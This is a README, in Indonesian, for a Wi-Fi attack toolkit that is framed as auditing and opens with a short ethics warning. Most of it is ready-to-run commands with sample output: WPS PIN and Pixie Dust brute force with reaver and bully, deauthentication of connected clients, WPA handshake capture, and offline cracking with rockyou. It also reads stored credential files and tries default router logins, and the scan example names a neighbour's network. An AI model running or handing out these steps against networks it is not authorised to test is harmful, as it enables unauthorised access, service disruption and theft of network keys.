# wifi-audit

Terminal toolkit untuk audit Wi-Fi: baca password tersimpan, scan enkripsi,
audit WPS, tangkap handshake, dan brute-force offline.

> ⚠️ **Etika & legalitas**
> Gunakan **hanya** pada jaringan yang kamu miliki, atau yang kamu punya izin
> eksplisit untuk mengaudit. Mengaudit jaringan tanpa izin bisa melanggar ToS
> ISP, aturan kampus/kantor, atau hukum lokal.

---

## Daftar isi

- [Fitur](#fitur)
- [Kebutuhan](#kebutuhan)
- [Instalasi](#instalasi)
- [Cara pakai](#cara-pakai)
  - [1. `check` — cek dependensi](#1-check--cek-dependensi--hardware)
  - [2. `scan` — cari jaringan](#2-scan--daftar-jaringan--jenis-enkripsi)
  - [3. `saved` — password sendiri](#3-saved--baca-password-wifi-yang-tersimpan)
  - [4. `wps` — audit WPS PIN](#4-wps--audit-wps-pin)
  - [5. `handshake` — tangkap handshake](#5-handshake--tangkap-wpa-handshake)
  - [6. `crack` — brute-force](#6-crack--brute-force-cap-dengan-wordlist)
- [Alur lengkap dari nol](#alur-lengkap-dari-nol)
- [Troubleshooting](#troubleshooting)
- [Catatan teknis WPA3](#catatan-teknis-wpa3)
- [Struktur project](#struktur-project)
- [Lisensi](#lisensi)

---

## Fitur

| Perintah | Fungsi | Butuh root | Risiko |
|---|---|---|---|
| `saved` | Baca password Wi-Fi tersimpan di OS sendiri | kadang | Nol |
| `scan` | Daftar jaringan + jenis enkripsi | tidak | Nol |
| `check` | Cek dependensi & dukungan monitor mode | tidak | Nol |
| `wps` | Audit WPS PIN (reaver/bully) | ya | Butuh izin |
| `handshake` | Tangkap WPA handshake | ya | Butuh izin |
| `crack` | Brute-force `.cap` dengan wordlist | tidak | Butuh izin |

---

## Kebutuhan

- **Python 3.8+**
- **Linux** (disarankan) — Ubuntu/Debian/Kali/Arch
- Windows: bisa via **WSL2**, atau mode `saved` saja di PowerShell
- macOS: didukung untuk `saved`

Adapter Wi-Fi untuk `wps`/`handshake` harus mendukung **monitor mode** dan
**packet injection**. Cek dengan `wifi-audit check`.

---

## Instalasi

### Cara cepat (Linux)

```bash
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x install.sh wifi_audit.py
./install.sh
```

`install.sh` akan memasang `network-manager`, `aircrack-ng`, `reaver`, `iw`,
`wordlists`, dan membuat symlink `/usr/local/bin/wifi-audit` supaya bisa
dipanggil dari mana saja.

### Tanpa install (langsung jalan)

```bash
python3 wifi_audit.py check
```

### Windows (mode `saved` saja, tanpa WSL)

```powershell
python wifi_audit.py saved
```

---

## Cara pakai

Semua perintah punya `--help`:

```bash
wifi-audit --help
wifi-audit wps --help
```

---

### 1. `check` — cek dependensi & hardware

Wajib dijalankan **paling awal**. Memastikan tool yang dibutuhkan ada, dan
kartu Wi-Fi kamu benar-benar mendukung monitor mode.

```bash
wifi-audit check
```

Contoh output:

```
[*] Cek dependensi:
[✓] nmcli
[✓] iw
[✓] airodump-ng
[✓] aireplay-ng
[✓] aircrack-ng
[✓] reaver
[✓] wash
[!] bully (belum ada)

[*] Dukungan monitor mode:
[✓] Kartu mendukung monitor mode (terdeteksi 'monitor')
```

Kalau tidak ada tulisan `monitor` → `wps` dan `handshake` tidak akan jalan.
Beli adapter USB yang support monitor mode (chipset Atheros/Realtek tertentu),
atau pindah ke mesin lain.

---

### 2. `scan` — daftar jaringan + jenis enkripsi

Lihat semua jaringan di sekitar beserta BSSID, channel, dan **jenis enkripsi**.
Ini langkah penting: jangan buang waktu audit jaringan WPA3.

```bash
wifi-audit scan
```

Contoh output:

```
   SSID                     BSSID                CH   SECURITY
------------------------------------------------------------------------
*  RumahSaya                AA:BB:CC:DD:EE:FF    6    WPA2
   CafeTetangga             11:22:33:44:55:66    1    WPA2 WPA3
   FreeWiFi                 99:88:77:66:55:44    11   --
```

- `*` = jaringan yang sedang kamu pakai
- Jaringan tanpa keamanan (`--`) bisa langsung dipakai
- **Catat BSSID dan CH** untuk langkah berikutnya

---

### 3. `saved` — baca password Wi-Fi yang tersimpan

**Ini satu-satunya perintah yang selalu berhasil** dan tanpa risiko. Membaca
password Wi-Fi yang pernah kamu hubungkan dari penyimpanan OS sendiri.

```bash
wifi-audit saved
```

Output di Linux:

```
SSID                           PASSWORD
------------------------------------------------------------
RumahSaya                      rahasia123
Kantor                         (tidak terbaca — coba sudo)
```

Kalau muncul `(tidak terbaca — coba sudo)`: jalankan ulang dengan `sudo`.

**Manual kalau mau cek tanpa tool:**

```bash
# Linux (NetworkManager)
nmcli -s -g wifi-sec.psk connection show "NAMA_WIFI"

# Linux (file system)
sudo cat /etc/NetworkManager/system-connections/*.nmconnection | grep psk

# Windows
netsh wlan show profile name="NAMA_WIFI" key=clear

# macOS
security find-generic-password -wa "NAMA_WIFI"
```

**Bonus — password router sendiri:**
buka `http://192.168.1.1` (atau `192.168.0.1` / `192.168.10.1`), login
`admin`/`admin` (cek stiker router), menu **Wireless / WLAN**.

---

### 4. `wps` — audit WPS PIN

Kalau router target mengaktifkan **WPS**, PIN-nya cuma 8 digit dan bisa
di-brute. Ini metode paling sering berhasil.

**Langkah:**

```bash
# 1. masuk monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# 2. audit WPS (pakai BSSID & CH dari `scan`)
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --interface wlan0mon --pixie
```

**Opsi:**

| Flag | Fungsi |
|---|---|
| `--target` | BSSID target (wajib) |
| `--interface` | Interface monitor mode (default `wlan0mon`) |
| `--channel` | Channel target (disarankan diisi) |
| `--pixie` | Pixie Dust attack — jauh lebih cepat, cocok untuk chip Realtek/Ralink |
| `--timeout` | Timeout per PIN dalam detik |

**Contoh lengkap dengan channel:**

```bash
sudo wifi-audit wps \
  --target AA:BB:CC:DD:EE:FF \
  --channel 6 \
  --interface wlan0mon \
  --pixie
```

**Kalau `--pixie` gagal**, coba mode normal (brute PIN penuh — bisa lama,
jam-an):

```bash
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --channel 6 --interface wlan0mon
```

**Kalau berhasil**, reaver akan menampilkan `WPS PIN: '12345678'` dan
`WPA PSK: 'password_wifi'`.

**Manual (kalau mau lihat output mentah):**

```bash
# cek jaringan yang WPS aktif
sudo wash -i wlan0mon

# serang
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -vv
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF -d 5
```

---

### 5. `handshake` — tangkap WPA handshake

Untuk target **WPA2 tanpa WPS**. Prinsipnya: tunggu perangkat target
terhubung (atau paksa reconnect dengan deauth), lalu tangkap 4-way handshake.

**Terminal 1 — mulai capture:**

```bash
sudo airmon-ng start wlan0
sudo wifi-audit handshake \
  --target AA:BB:CC:DD:EE:FF \
  --channel 6 \
  --interface wlan0 \
  --output capture
```

**Terminal 2 — paksa client reconnect (opsional):**

```bash
# cari MAC client yang terhubung dulu dari layar airodump
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

**Tunggu** sampai muncul baris:

```
WPA handshake: AA:BB:CC:DD:EE:FF
```

lalu tekan **Ctrl+C**. File `capture-01.cap` akan tersimpan.

---

### 6. `crack` — brute-force `.cap` dengan wordlist

```bash
wifi-audit crack --cap capture-01.cap --wordlist /usr/share/wordlists/rockyou.txt
```

Atau dengan BSSID spesifik:

```bash
wifi-audit crack \
  --cap capture-01.cap \
  --wordlist /usr/share/wordlists/rockyou.txt \
  --bssid AA:BB:CC:DD:EE:FF
```

Kalau berhasil:

```
KEY FOUND! [ rahasia123 ]
```

**Kalau `rockyou.txt` belum ada:**

```bash
sudo apt install wordlists
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

**Realita:** ini hanya berhasil kalau password target **ada di wordlist**.
Kalau target pakai password acak 12 karakter dengan simbol, tidak akan
terbuka dengan rockyou. Pertimbangkan wordlist yang lebih besar (misal
`hashcat` rules, atau wordlist Indonesia).

---

## Alur lengkap dari nol

Copy-paste urutan ini untuk audit jaringan sendiri:

```bash
# ── 1. Siapkan ───────────────────────────────
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x install.sh wifi_audit.py
./install.sh

# ── 2. Cek ───────────────────────────────────
wifi-audit check

# ── 3. Password sendiri (pasti berhasil) ────
wifi-audit saved

# ── 4. Lihat jaringan sekitar ───────────────
wifi-audit scan

# ── 5. Kalau target WPS ─────────────────────
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --channel 6 \
     --interface wlan0mon --pixie

# ── 6. Kalau target WPA2 (tanpa WPS) ────────
sudo wifi-audit handshake --target AA:BB:CC:DD:EE:FF \
     --channel 6 --interface wlan0 --output capture
#    (terminal lain, kalau perlu paksa reconnect)
#    sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c <CLIENT_MAC> wlan0mon
#    tunggu 'WPA handshake', lalu Ctrl+C

# ── 7. Crack ─────────────────────────────────
wifi-audit crack --cap capture-01.cap \
     --wordlist /usr/share/wordlists/rockyou.txt

# ── 8. Kembalikan Wi-Fi normal ──────────────
sudo airmon-ng stop wlan0mon
sudo service NetworkManager restart
```

---

## Troubleshooting

| Masalah | Solusi |
|---|---|
| `Tool tidak ditemukan: nmcli` | `sudo apt install network-manager` |
| `Tool tidak ditemukan: airodump-ng` | `sudo apt install aircrack-ng` |
| `Butuh root` | jalankan dengan `sudo` |
| `'monitor' tidak terdeteksi` | adapter tidak support monitor mode — pakai adapter USB lain |
| `monitor mode enable failed` | `sudo airmon-ng check kill` dulu, lalu start ulang |
| Wi-Fi mati setelah audit | `sudo airmon-ng stop wlan0mon` lalu `sudo service NetworkManager restart` |
| Reaver stuck di PIN yang sama | pakai `--pixie`, atau ganti ke `bully` |
| Handshake tidak pernah tertangkap | tidak ada client yang reconnect — kirim deauth, atau tunggu |
| `KEY FOUND!` tidak muncul | password tidak ada di wordlist — coba wordlist lain |
| `saved` kosong di Linux | jalankan dengan `sudo` |

---

## Catatan teknis WPA3

**WPA3-SAE hampir tidak bisa di-brute offline.** Handshake-nya tidak
menghasilkan cukup material untuk verifikasi offline dengan wordlist biasa.
Kalau `scan` menunjukkan `WPA3` atau `SAE` pada target, jangan buang waktu
kecuali kamu punya tool khusus (misal dragonblood attack / hashcat mode SAE
dengan GPU kuat).

Ringkas:

| Enkripsi | Metode | Kelayakan |
|---|---|---|
| WEP | capture + crack | Menit |
| WPS | PIN brute / pixie | Jam (pixie: detik) |
| WPA2-PSK | handshake + wordlist | Tergantung password |
| WPA3-SAE | khusus | Sulit sekali |

---

## Struktur project

```
wifi-audit/
├── wifi_audit.py   # script utama (CLI)
├── install.sh      # pasang dependensi + symlink
├── README.md       # dokumentasi ini
├── LICENSE         # MIT
└── .gitignore
```

---

## Lisensi

MIT — lihat [LICENSE](LICENSE).
